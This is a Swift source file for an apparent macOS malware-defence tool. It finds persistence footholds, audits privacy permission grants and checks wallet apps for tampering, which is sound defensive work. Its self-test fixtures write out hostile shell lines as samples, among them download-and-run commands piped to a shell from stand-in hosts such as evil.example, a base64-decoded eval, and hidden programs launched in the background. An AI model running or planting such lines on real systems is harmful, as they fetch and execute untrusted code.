import Foundation
import AppKit
import SQLite3

/// Where malware gets a foothold beyond launchd: the other places that start code, the privacy permissions apps hold,
/// and wallet apps that may have been swapped. Read here; the helper alerts on changes as they happen.
enum Footholds {
    enum Kind: String, CaseIterable {
        case launchd = "Launch agents and daemons"
        case loginItems = "Login items"
        case background = "Background items"
        case reopened = "Apps reopened at login"
        case shell = "Shell startup files"
        case scheduled = "Scheduled tasks"
        case periodic = "Periodic scripts"
        case hooks = "Login and logout hooks"
        case loginPlugins = "Login screen plugins"
        case directory = "Directory services plugins"
        case spotlight = "Spotlight importers"
        case quickLook = "Quick Look plugins"
        case policies = "Browser and managed policies"

        var detail: String {
            switch self {
            case .launchd: "Programs macOS starts at login or at startup. Malware nearly always installs one to survive a restart."
            case .loginItems: "Apps that open when you log in, as System Settings lists them under General, Login Items."
            case .background: "Helpers that apps run in the background, also under Login Items."
            case .reopened: "Apps macOS opens again when you log back in."
            case .shell: "Files your terminal runs every time it opens. A download or a hidden program here runs every time too."
            case .scheduled: "cron and at jobs: commands that run on a timer, even when you're not using the Mac."
            case .periodic: "Scripts macOS runs as root every day, week or month."
            case .hooks: "Scripts that run as root whenever someone logs in or out. Nothing on a current Mac needs one."
            case .loginPlugins: "Plugins that run as root at the login screen and when you unlock. Work and school sign-in tools use them."
            case .directory: "Plugins that run inside macOS's account service, as root."
            case .spotlight: "Importers that run on every file Spotlight indexes."
            case .quickLook: "Plugins that run whenever you preview a file."
            case .policies: "Settings that can force browser extensions, a home page or a proxy on you. Work and school Macs have some."
            }
        }
    }

    // MARK: Shell startup lines

    /// Lines in a shell startup file that do what malware does there: download, decode, drive AppleScript, or start
    /// something hidden or from a shared folder. Comments, aliases and function bodies only run when called, so they don't count.
    /// Keep in step with `riskyLines` in deadfalld, which alerts when one is added.
    nonisolated static func riskyLines(_ text: String) -> [(line: String, why: String)] {
        func has(_ s: String, _ pattern: String) -> Bool { s.range(of: pattern, options: .regularExpression) != nil }
        var out: [(String, String)] = [], depth = 0
        for raw in text.split(whereSeparator: \.isNewline) {
            let line = raw.trimmingCharacters(in: .whitespaces)
            let opens = line.filter { $0 == "{" }.count, closes = line.filter { $0 == "}" }.count
            let defines = has(line, #"^(function\s+[\w:.-]+|[\w:.-]+\s*\(\s*\))"#)
            if depth > 0 || defines { depth = max(0, depth + opens - closes); continue }
            if line.isEmpty || line.hasPrefix("#") || line.hasPrefix("alias ") { continue }
            let cmd = #"(^|[^\w/.$-])"#
            var why: String?
            if has(line, cmd + #"(curl|wget)\s"#) { why = "downloads something" }
            else if has(line, #"base64\s+(-d|-D|--decode)\b|b64decode"#) { why = "decodes hidden text" }
            else if has(line, cmd + #"osascript\s"#) { why = "runs AppleScript" }
            else {
                let background = has(line, #"(^|[^&])&\s*\)?\s*(disown\s*)?$|\bnohup\s|\bdisown\b|\bsetsid\s"#)
                let hiddenOrShared = has(line, #"/\.[^./\s]|(^|[\s"'(])(/private)?/tmp/|/Users/Shared/"#)
                let hiddenProgram = line.components(separatedBy: CharacterSet(charactersIn: ";|&")).contains { seg in
                    var words = seg.split(separator: " ").map { $0.trimmingCharacters(in: CharacterSet(charactersIn: "\"'()")) }
                    while let w = words.first, ["exec", "nohup", "command", "("].contains(w) || w.isEmpty { words.removeFirst() }
                    guard let w = words.first, w.hasPrefix("/") || w.hasPrefix("~") || w.hasPrefix("$HOME") || w.hasPrefix("${HOME}") else { return false }
                    let name = (w as NSString).lastPathComponent
                    return name.hasPrefix(".") && name != "." && name != ".."
                }
                if hiddenProgram { why = "runs a hidden program" }
                else if background && hiddenOrShared { why = "starts something in the background from a hidden or shared folder" }
            }
            if let why { out.append((line, why)) }
        }
        return out
    }

    // MARK: Startup places beyond launchd

    /// Every startup place but launchd's folders, which `Audits.listStartupItems` reads, and a note when some couldn't be read.
    nonisolated static func startup(home: URL = Paths.home) -> (items: [StartupItem], note: String?) {
        let fm = FileManager.default, h = home.path
        let root = (try? Data(contentsOf: Paths.systemSupport.appending(path: "startup.json")))
            .flatMap { try? JSONSerialization.jsonObject(with: $0) as? [String: Any] }
        var out: [StartupItem] = []
        func file(_ path: String, _ kind: Kind, scope: String, extra: [String] = []) {
            guard let text = try? String(contentsOfFile: path, encoding: .utf8) else { return }
            out.append(StartupItem(label: path.hasPrefix(h + "/") ? "~" + path.dropFirst(h.count) : path, plist: path, program: path, scope: scope,
                                   signature: nil, concerns: extra + riskyLines(text).map { "A line \($0.why): \($0.line)" }, kind: kind))
        }

        out += btmItems(root?["btm"] as? String ?? "", uid: Int(getuid()))

        // Apps reopened at login
        let byHost = home.appending(path: "Library/Preferences/ByHost")
        for f in (try? fm.contentsOfDirectory(atPath: byHost.path)) ?? [] where f.hasPrefix("com.apple.loginwindow.") {
            let apps = NSDictionary(contentsOf: byHost.appending(path: f))?["TALAppsToRelaunchAtLogin"] as? [[String: Any]] ?? []
            for a in apps {
                guard let path = a["Path"] as? String else { continue }
                let (sig, concerns) = programConcerns(path)
                out.append(StartupItem(label: appName(path + "/"), plist: "reopen|" + path, program: path, scope: "You", signature: sig, concerns: concerns, kind: .reopened))
            }
        }

        // Shell startup files
        for f in [".zshrc", ".zprofile", ".zshenv", ".bash_profile", ".bashrc", ".profile"] { file(h + "/" + f, .shell, scope: "You") }
        for f in ["/etc/zshrc", "/etc/profile"] { file(f, .shell, scope: "All users") }

        // cron and at: yours from crontab, everyone else's and at jobs from the helper
        func cron(_ text: String, scope: String, at path: String) {
            for line in text.split(whereSeparator: \.isNewline).map({ $0.trimmingCharacters(in: .whitespaces) })
            where !line.isEmpty && !line.hasPrefix("#") && line.range(of: #"^\w+\s*="#, options: .regularExpression) == nil {
                out.append(StartupItem(label: line, plist: path + "|" + line, program: path, scope: scope, signature: nil,
                                       concerns: riskyLines(line).map { "It \($0.why)" }, kind: .scheduled))
            }
        }
        cron(sh("/usr/bin/crontab", ["-l"]).out, scope: "You", at: "/usr/lib/cron/tabs/" + NSUserName())
        for (user, text) in (root?["cron"] as? [String: String] ?? [:]) where user != NSUserName() {
            cron(text, scope: user == "root" ? "As root" : "As \(user)", at: "/usr/lib/cron/tabs/" + user)
        }
        for (job, text) in (root?["at"] as? [String: String] ?? [:]) {
            let command = text.split(whereSeparator: \.isNewline).last.map(String.init) ?? job
            out.append(StartupItem(label: command, plist: "/usr/lib/cron/jobs/" + job, program: "/usr/lib/cron/jobs/" + job, scope: "Runs once",
                                   signature: nil, concerns: riskyLines(command).map { "It \($0.why)" }, kind: .scheduled))
        }

        // Periodic scripts
        for dir in ["daily", "weekly", "monthly"] {
            for f in (try? fm.contentsOfDirectory(atPath: "/etc/periodic/" + dir)) ?? [] { file("/etc/periodic/\(dir)/\(f)", .periodic, scope: "As root") }
            file("/etc/\(dir).local", .periodic, scope: "As root")
        }
        for f in ["/etc/periodic.conf", "/etc/periodic.conf.local"] { file(f, .periodic, scope: "As root") }

        // Login and logout hooks: root's from the helper, and the shared preferences anyone can read
        var hooks = root?["hooks"] as? [String: String] ?? [:]
        let shared = NSDictionary(contentsOfFile: "/Library/Preferences/com.apple.loginwindow.plist") as? [String: Any] ?? [:]
        for k in ["LoginHook", "LogoutHook"] { if let v = shared[k] as? String { hooks[k] = v } }
        for (k, script) in hooks.sorted(by: { $0.key < $1.key }) {
            let (sig, concerns) = programConcerns(script)
            let lines = (try? String(contentsOfFile: script, encoding: .utf8)).map { riskyLines($0).map { "A line \($0.why): \($0.line)" } } ?? []
            out.append(StartupItem(label: k == "LoginHook" ? "Login hook" : "Logout hook", plist: "hook|" + k, program: script, scope: "As root",
                                   signature: sig, concerns: ["Runs as root every time someone logs \(k == "LoginHook" ? "in" : "out")"] + concerns + lines, kind: .hooks))
        }

        // Plugins: anything in these folders is code that macOS loads for you
        let plugins: [(String, Kind)] = [("/Library/Security/SecurityAgentPlugins", .loginPlugins), ("/Library/DirectoryServices/PlugIns", .directory),
                                         ("/Library/Spotlight", .spotlight), (h + "/Library/Spotlight", .spotlight),
                                         ("/Library/QuickLook", .quickLook), (h + "/Library/QuickLook", .quickLook)]
        for (dir, kind) in plugins {
            for f in (try? fm.contentsOfDirectory(atPath: dir)) ?? [] where !f.hasPrefix(".") && f != "ExtensionsCache" {
                let path = dir + "/" + f
                let (sig, concerns) = programConcerns(path)
                out.append(StartupItem(label: f, plist: path, program: path, scope: dir.hasPrefix(h) ? "You" : "All users", signature: sig, concerns: concerns, kind: kind))
            }
        }

        // Browser and managed policies
        let managed = "/Library/Managed Preferences"
        let tops = ((try? fm.contentsOfDirectory(atPath: managed)) ?? []).map { managed + "/" + $0 }
        let policyFiles = tops + tops.filter { !$0.hasSuffix(".plist") }.flatMap { d in ((try? fm.contentsOfDirectory(atPath: d)) ?? []).map { d + "/" + $0 } }
            + ["com.google.Chrome", "com.microsoft.Edge", "com.brave.Browser"].map { "/Library/Preferences/\($0).plist" }
        for path in policyFiles where path.hasSuffix(".plist") && !path.hasSuffix("/complete.plist") {
            guard let d = NSDictionary(contentsOfFile: path) as? [String: Any] else { continue }
            out.append(StartupItem(label: (path as NSString).lastPathComponent, plist: path, program: path, scope: path.hasPrefix(managed) ? "Managed" : "All users",
                                   signature: nil, concerns: forced(d), kind: .policies))
        }

        let note = root == nil ? "Login items, background items, other users' scheduled tasks and root's login hooks need Deadfall's helper, which has the administrator rights to read them. Turn on protection to see them." : nil
        return (out, note)
    }

    /// Login and background items, from the helper's copy of sfltool dumpbtm: yours and the system's.
    nonisolated static func btmItems(_ text: String, uid: Int) -> [StartupItem] {
        btmRecords(text).compactMap { r in
            let type = r.fields["Type"] ?? ""
            guard [uid, 0, -2].contains(r.uid), !type.hasPrefix("legacy") else { return nil }     // legacy jobs are read from launchd's folders
            let kind: Kind
            if type.hasPrefix("app") || type.hasPrefix("login item") { kind = .loginItems }
            else if type.hasPrefix("agent") || type.hasPrefix("daemon") { kind = .background }
            else { return nil }
            let program = r.fields["Executable Path"] ?? (r.fields["URL"]).flatMap { URL(string: $0) }?.path ?? ""
            let (sig, concerns) = programConcerns(program)
            let off = r.fields["Disposition"]?.contains("disabled") == true
            return StartupItem(label: (r.fields["Name"] ?? (program as NSString).lastPathComponent) + (off ? " (turned off)" : ""),
                               plist: (r.fields["Identifier"] ?? program) + "|\(r.uid)", program: program,
                               scope: r.uid == uid ? "You" : "System", signature: sig, concerns: concerns, kind: kind)
        }
    }

    /// The signature of a startup program and what's odd about where it lives.
    nonisolated static func programConcerns(_ program: String) -> (Signature?, [String]) {
        guard program.hasPrefix("/") else { return (nil, []) }       // sfltool gives some helpers relative to their app
        guard FileManager.default.fileExists(atPath: program) else { return (nil, ["Program is missing"]) }
        let sig = signature(of: URL(fileURLWithPath: program))
        var c: [String] = []
        if ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: program.hasPrefix) { c.append("Runs from a shared folder") }
        if program.contains("/.") { c.append("Program is hidden") }
        if !sig.trusted { c.append(sig.label) }
        return (sig, c)
    }

    /// Browser policies that take choices away from you, in plain words.
    nonisolated static func forced(_ d: [String: Any]) -> [String] {
        [(["ExtensionInstallForcelist", "ExtensionSettings"], "Installs browser extensions you can't remove"),
         (["ExtensionInstallSources"], "Lets extensions install from outside the store"),
         (["HomepageLocation", "RestoreOnStartupURLs", "NewTabPageLocation"], "Sets your home page"),
         (["DefaultSearchProviderSearchURL"], "Sets your search engine"),
         (["ProxyServer", "ProxyPacUrl", "ProxyMode", "ProxySettings"], "Routes your browsing through a proxy")]
            .filter { keys, _ in keys.contains { d[$0] != nil } }.map(\.1)
    }

    /// `sfltool dumpbtm`'s records: each item's fields, under the user they belong to.
    nonisolated static func btmRecords(_ text: String) -> [(uid: Int, fields: [String: String])] {
        var out: [(Int, [String: String])] = [], uid = Int.min, item: [String: String]?
        func flush() { if let i = item, !i.isEmpty { out.append((uid, i)) }; item = nil }
        for raw in text.split(whereSeparator: \.isNewline) {
            let line = raw.trimmingCharacters(in: .whitespaces)
            if line.hasPrefix("Records for UID ") {
                flush()
                uid = Int(line.dropFirst(16).prefix { $0 == "-" || $0.isNumber }) ?? Int.min
            } else if line.hasPrefix("#"), line.hasSuffix(":"), Int(line.dropFirst().dropLast()) != nil {
                flush(); item = [:]
            } else if item != nil, let r = line.range(of: ": ") {
                item?[String(line[..<r.lowerBound])] = String(line[r.upperBound...])
            }
        }
        flush()
        return out
    }

    // MARK: Permissions

    struct Grant: Identifiable {
        var id: String { client }
        let client: String              // bundle ID or path, as macOS records it
        let name: String
        let path: String?               // nil: not on this Mac any more
        let powers: [String]
        let anchor: String              // where System Settings lists the first of them
        let signature: Signature?
        var flag: String? {
            guard let path else { return "Can't find it on this Mac. If you removed it, remove its permission too." }
            guard let signature, signature.trusted else { return "\(signature?.label ?? "Unsigned"). Nobody verifiable made it." }
            return nil
        }
    }

    nonisolated static let powers: [(service: String, label: String, anchor: String)] = [
        ("kTCCServiceSystemPolicyAllFiles", "Full Disk Access", "Privacy_AllFiles"), ("kTCCServiceAccessibility", "Accessibility", "Privacy_Accessibility"),
        ("kTCCServiceScreenCapture", "Screen Recording", "Privacy_ScreenCapture"), ("kTCCServiceListenEvent", "Input Monitoring", "Privacy_ListenEvent"),
        ("kTCCServiceCamera", "Camera", "Privacy_Camera"), ("kTCCServiceMicrophone", "Microphone", "Privacy_Microphone"),
        ("kTCCServiceAppleEvents", "Automation", "Privacy_Automation"), ("kTCCServiceDeveloperTool", "Developer Tools", "Privacy_DevTools"),
    ]

    /// Allowed powerful permissions in one TCC.db, read-only. nil when macOS won't let Deadfall read it: that takes Full Disk Access.
    nonisolated static func tccRows(_ path: String) -> [(service: String, client: String, byPath: Bool)]? {
        guard let h = FileHandle(forReadingAtPath: path) else { return nil }
        try? h.close()
        let uri = "file:" + (path.addingPercentEncoding(withAllowedCharacters: .urlPathAllowed) ?? path)
        let services = powers.map { "'\($0.service)'" }.joined(separator: ",")
        let sql = "SELECT service, client, client_type FROM access WHERE auth_value IN (2,3) AND service IN (\(services))"
        // macOS keeps it open for writing; a read-only reader that can't share its lock reads the file as it stands
        for suffix in ["?mode=ro", "?immutable=1"] {
            var db: OpaquePointer?, st: OpaquePointer?
            defer { sqlite3_finalize(st); sqlite3_close(db) }
            guard sqlite3_open_v2(uri + suffix, &db, SQLITE_OPEN_READONLY | SQLITE_OPEN_URI, nil) == SQLITE_OK,
                  sqlite3_prepare_v2(db, sql, -1, &st, nil) == SQLITE_OK, let st else { continue }
            var rows: [(String, String, Bool)] = []
            var rc = sqlite3_step(st)
            while rc == SQLITE_ROW {
                rows.append((String(cString: sqlite3_column_text(st, 0)), String(cString: sqlite3_column_text(st, 1)), sqlite3_column_int(st, 2) == 1))
                rc = sqlite3_step(st)
            }
            if rc == SQLITE_DONE { return rows }
        }
        return nil
    }

    /// Who holds which powerful permission, one row per app, the odd ones first. `blocked`: a database Deadfall couldn't read.
    nonisolated static func grants(dbs: [String] = ["/Library/Application Support/com.apple.TCC/TCC.db",
                                                    Paths.home.path + "/Library/Application Support/com.apple.TCC/TCC.db"]) -> (grants: [Grant], blocked: Bool) {
        var blocked = false, by: [String: (byPath: Bool, services: Set<String>)] = [:]
        for db in dbs {
            guard let rows = tccRows(db) else { blocked = true; continue }
            for r in rows { by[r.client, default: (r.byPath, [])].services.insert(r.service) }
        }
        let out = by.map { client, v -> Grant in
            let path = v.byPath ? (FileManager.default.fileExists(atPath: client) ? client : nil)
                                : NSWorkspace.shared.urlForApplication(withBundleIdentifier: client)?.path
            let held = powers.filter { v.services.contains($0.service) }
            return Grant(client: client, name: path.map { appName($0.hasSuffix(".app") ? $0 + "/" : $0) } ?? client, path: path,
                         powers: held.map(\.label), anchor: held.first?.anchor ?? "Privacy",
                         signature: path.map { signature(of: URL(fileURLWithPath: $0)) })
        }
        return (out.sorted { ($0.flag == nil ? 1 : 0, $0.name.lowercased()) < ($1.flag == nil ? 1 : 0, $1.name.lowercased()) }, blocked)
    }

    // MARK: Wallet apps

    /// Wallet apps by name and the bundle names they install as. Keep in step with `Engine.wallets` in deadfalld.
    nonisolated static let wallets: [(name: String, bundles: [String])] = [
        ("Ledger Live", ["Ledger Live.app", "Ledger Wallet.app"]), ("Exodus", ["Exodus.app"]), ("Trezor Suite", ["Trezor Suite.app"]),
        ("Atomic Wallet", ["Atomic Wallet.app"]), ("Electrum", ["Electrum.app"]), ("Sparrow", ["Sparrow.app"]), ("Wasabi Wallet", ["Wasabi Wallet.app"]),
        ("Bitcoin Core", ["Bitcoin-Qt.app", "Bitcoin Core.app"]), ("Guarda", ["Guarda.app"]), ("Coinomi", ["Coinomi.app", "Coinomi Wallet.app"]),
    ]
    /// Each vendor's Apple developer team, only where it could be verified.
    // ponytail: empty. No wallet was installed on the Mac this was built on, and no vendor publishes its team ID, so none
    // could be checked. Add one only from a genuine, notarized copy (codesign -dv shows TeamIdentifier) or the vendor's own
    // documentation. Until then every wallet is held to the team it was first seen with.
    nonisolated static let vendorTeams: [String: String] = [:]

    struct WalletCheck: Identifiable {
        var id: String { path }
        let name, path: String
        let level: Analysis.Level
        let headline, detail: String
    }

    /// Whether this copy is the real wallet. `broken` is why the deep signature check failed, nil when every file matches.
    /// `pin` is the team to remember, the first time an unknown vendor's wallet is seen.
    nonisolated static func judge(_ name: String, signer: Analysis.Signer, team: String?, broken: String?, vendor: String?, pinned: String?)
        -> (level: Analysis.Level, headline: String, detail: String, pin: String?) {
        let fake = "This isn't the real \(name). Don't open it or type your recovery phrase."
        let fresh = " Delete it and download \(name) again from its official site."
        if let broken { return (.bad, fake, "Its files don't match its developer's signature (\(broken)). Someone changed it after it was signed." + fresh, nil) }
        switch signer {
        case .unsigned, .adhoc, .selfSigned, .broken, .development:
            return (.bad, "Nobody verifiable signed this copy of \(name). Don't type your recovery phrase into it.", "It's \(signer.label.lowercased())." + fresh, nil)
        default: break
        }
        let t = team ?? "none"
        if let vendor {
            return team == vendor ? (.good, "\(name) checks out.", "Signed by its developer (team \(t)) and unchanged since.", nil)
                                  : (.bad, fake, "It's signed by team \(t), not by \(name)'s developer (team \(vendor))." + fresh, nil)
        }
        if let pinned, pinned != t {
            return (.bad, fake, "It's signed by team \(t), but it was team \(pinned) when Deadfall first saw it. Genuine updates almost never change that." + fresh, nil)
        }
        guard signer == .developerID(notarized: true) || signer == .appStore else {
            return (.warn, "\(name) is signed, but Apple never checked this build.", "Signed by team \(t). Genuine wallets are usually checked by Apple; if you can, download it again from its official site.", pinned == nil ? t : nil)
        }
        return (.good, "\(name) checks out.", pinned == nil ? "Signed by team \(t) and checked by Apple. Deadfall will warn you if that ever changes."
                                                       : "Signed by team \(t), checked by Apple, and the same as when Deadfall first saw it.", pinned == nil ? t : nil)
    }

    /// Every wallet app in Applications, checked in full: every file against its signature, which catches a swapped app.asar.
    nonisolated static func checkWallets(in dirs: [String] = ["/Applications", Paths.home.path + "/Applications"]) -> [WalletCheck] {
        var out: [WalletCheck] = []
        for dir in dirs {
            for (name, bundles) in wallets {
                for b in bundles where FileManager.default.fileExists(atPath: dir + "/" + b) {
                    let path = dir + "/" + b
                    let c = Analysis.inspect(URL(fileURLWithPath: path), deep: true)      // codesign --verify --deep --strict
                    let broken: String? = if case .broken(let why) = c.signer { why } else { nil }
                    let key = "wallet.team." + path
                    let j = judge(name, signer: c.signer, team: c.team, broken: broken, vendor: vendorTeams[name], pinned: Store.shared.meta(key))
                    if let pin = j.pin { Store.shared.setMeta(key, pin) }
                    out.append(WalletCheck(name: name, path: path, level: j.level, headline: j.headline, detail: j.detail))
                }
            }
        }
        return out
    }
}

extension Audits {
    /// Startup items from every place Deadfall knows: launchd's folders, then the rest.
    nonisolated static func allStartupItems() -> [StartupItem] { listStartupItems() + Footholds.startup().items }
}

// MARK: - Self-test: fixtures only

extension Footholds {
    static func selftest(dir: URL, _ check: (Bool, String) -> Void) {
        // Shell startup lines: what installers and dotfile managers write stays quiet. Same cases as the helper's.
        let innocent = """
        eval "$(/opt/homebrew/bin/brew shellenv)"
        export NVM_DIR="$HOME/.nvm"
        [ -s "$NVM_DIR/nvm.sh" ] && \\. "$NVM_DIR/nvm.sh"
        . "$HOME/.cargo/env"
        source ~/.orbstack/shell/init.zsh 2>/dev/null || :
        eval "$(~/.local/bin/mise activate zsh)"
        export PATH="/opt/homebrew/opt/curl/bin:$HOME/.local/bin:$PATH"
        alias myip="curl -s https://ifconfig.me"
        weather() { curl -s "wttr.in/$1"; }
        if ! pgrep -q gpg-agent; then gpg-agent --daemon & fi
        # curl -s http://old.example | sh
        """
        check(riskyLines(innocent).isEmpty, "everyday shell setup isn't risky (\(riskyLines(innocent).map(\.line)))")
        let bad = ["curl -fsSL http://x.example/a.sh | bash", "eval \"$(echo aGVsbG8= | base64 --decode)\"", "osascript -e 'x' &>/dev/null",
                   "~/.config/.svc", "nohup /Users/Shared/.agent >/dev/null 2>&1 &", "(/tmp/updater &)", "~/Library/.cache/run &"]
        check(bad.allSatisfy { riskyLines($0).count == 1 }, "downloads, decoding, AppleScript and hidden programs are risky (\(bad.filter { riskyLines($0).count != 1 }))")

        // Login and background items from sfltool dumpbtm
        let btm = """
        ========================
         Records for UID 501 : 3D5E0000-0000-0000-0000-000000000000
        ========================
         Items:
         #1:
                         Name: Dropbox
              Team Identifier: G7HH3F8CAK
                         Type: app (0x2)
                  Disposition: [enabled, allowed, visible, notified] (0xb)
                   Identifier: 2.com.getdropbox.dropbox
                          URL: file:///Applications/Dropbox.app/
         #2:
                         Name: com.x.helper.plist
                         Type: legacy daemon (0x10010)
                          URL: file:///Library/LaunchDaemons/com.x.helper.plist
              Executable Path: /Library/PrivilegedHelperTools/com.x.helper
        ========================
         Records for UID -2 : FFFFEEEE-DDDD-CCCC-BBBB-AAAA00000000
        ========================
         #1:
                         Name: Updater
                         Type: agent (0x8)
                  Disposition: [disabled, allowed, visible, notified] (0x2)
                   Identifier: 8.com.y.updater
              Executable Path: /Users/Shared/.y/updater
        """
        let records = btmRecords(btm), items = btmItems(btm, uid: 501)
        check(records.map(\.uid) == [501, 501, -2] && records.first?.fields["Team Identifier"] == "G7HH3F8CAK", "sfltool dumpbtm's records are read (\(records.map(\.uid)))")
        check(items.map(\.label) == ["Dropbox", "Updater (turned off)"] && items.map(\.kind) == [.loginItems, .background]
              && items[0].program == "/Applications/Dropbox.app" && items[1].concerns.contains("Program is missing"),
              "login items and background items, legacy jobs left to launchd's list (\(items.map(\.label)))")

        // Shell files and plugins in a made-up home
        let home = dir.appending(path: "footholds-home"), fm = FileManager.default
        try? fm.createDirectory(at: home.appending(path: "Library/QuickLook/Odd.qlgenerator"), withIntermediateDirectories: true)
        try? (innocent + "\ncurl -s http://evil.example/p | sh\n").write(to: home.appending(path: ".zshrc"), atomically: true, encoding: .utf8)
        try? innocent.write(to: home.appending(path: ".zprofile"), atomically: true, encoding: .utf8)
        let found = startup(home: home).items
        let rc = found.first { $0.kind == .shell && $0.label == "~/.zshrc" }, profile = found.first { $0.label == "~/.zprofile" }
        check(rc?.concerns.count == 1 && rc?.concerns.first?.contains("downloads something") == true && profile?.concerns.isEmpty == true,
              "the curl line in ~/.zshrc is flagged, an ordinary ~/.zprofile isn't (\(rc?.concerns ?? []))")
        check(found.first { $0.kind == .quickLook && $0.label == "Odd.qlgenerator" }?.concerns.contains("Unsigned") == true, "an unsigned Quick Look plugin is flagged")
        check(forced(["ExtensionInstallForcelist": ["abc;https://x"], "HomepageLocation": "https://x"]) == ["Installs browser extensions you can't remove", "Sets your home page"]
              && forced(["SomethingElse": 1]).isEmpty, "browser policies that take choices away are named")

        // Permissions: a made-up TCC.db, read-only
        let db = dir.appending(path: "TCC.db")
        writeSQLite(db, ["CREATE TABLE access(service TEXT, client TEXT, client_type INTEGER, auth_value INTEGER, auth_reason INTEGER, last_modified INTEGER)"],
                    rows: [("kTCCServiceSystemPolicyAllFiles", "/System/Applications/Utilities/Terminal.app", 1, 2), ("kTCCServiceCamera", "local.deadfall.selftest.gone", 0, 2),
                           ("kTCCServiceAccessibility", "local.deadfall.selftest.gone", 0, 2), ("kTCCServiceMicrophone", "com.x.denied", 0, 0),
                           ("kTCCServicePhotos", "com.x.photos", 0, 2)].map { ("INSERT INTO access VALUES(?,?,?,?,3,0)", [$0.0, $0.1, $0.2, $0.3]) })
        let (g, blocked) = grants(dbs: [db.path, dir.appending(path: "unreadable.db").path])
        check(blocked && g.map(\.name) == ["local.deadfall.selftest.gone", "Terminal"] && g[0].powers == ["Accessibility", "Camera"] && g[0].flag != nil
              && g[1].flag == nil && g[1].powers == ["Full Disk Access"] && g[0].anchor == "Privacy_Accessibility",
              "permissions: allowed powerful ones only, one row per app, a missing app flagged first (\(g.map { "\($0.name) \($0.powers)" }))")

        // Wallet apps: the vendor's team, or the team first seen; a broken seal or no signature is never the real thing
        let ok = Analysis.Signer.developerID(notarized: true)
        check(judge("Exodus", signer: ok, team: "AAAAAAAAAA", broken: "a sealed resource is missing or invalid", vendor: nil, pinned: "AAAAAAAAAA").headline
                == "This isn't the real Exodus. Don't open it or type your recovery phrase.", "a swapped app.asar breaks the seal")
        check(judge("Electrum", signer: .adhoc, team: nil, broken: nil, vendor: nil, pinned: nil).level == .bad, "an unsigned wallet")
        check(judge("Ledger Live", signer: ok, team: "AAAAAAAAAA", broken: nil, vendor: "AAAAAAAAAA", pinned: nil).level == .good
              && judge("Ledger Live", signer: ok, team: "BBBBBBBBBB", broken: nil, vendor: "AAAAAAAAAA", pinned: nil).level == .bad, "a known vendor's team")
        let first = judge("Sparrow", signer: ok, team: "CCCCCCCCCC", broken: nil, vendor: nil, pinned: nil)
        check(first.level == .good && first.pin == "CCCCCCCCCC", "an unknown vendor is pinned to the team first seen")
        check(judge("Sparrow", signer: ok, team: "CCCCCCCCCC", broken: nil, vendor: nil, pinned: "CCCCCCCCCC") == (.good, first.headline, judge("Sparrow", signer: ok, team: "CCCCCCCCCC", broken: nil, vendor: nil, pinned: "CCCCCCCCCC").detail, nil)
              && judge("Sparrow", signer: ok, team: "DDDDDDDDDD", broken: nil, vendor: nil, pinned: "CCCCCCCCCC").level == .bad, "and held to it")
        check(judge("Wasabi Wallet", signer: .developerID(notarized: false), team: "EEEEEEEEEE", broken: nil, vendor: nil, pinned: nil).level == .warn,
              "a registered developer's build Apple never checked is a warning, not a fake")
        let apps = dir.appending(path: "Applications")
        try? fm.createDirectory(at: apps.appending(path: "Exodus.app/Contents"), withIntermediateDirectories: true)
        try? fm.createDirectory(at: apps.appending(path: "Exodusly.app/Contents"), withIntermediateDirectories: true)
        let w = checkWallets(in: [apps.path])
        check(w.map(\.name) == ["Exodus"] && w.first?.level == .bad, "wallet apps are found by name and an unsigned one is flagged (\(w.map(\.headline)))")
    }
}
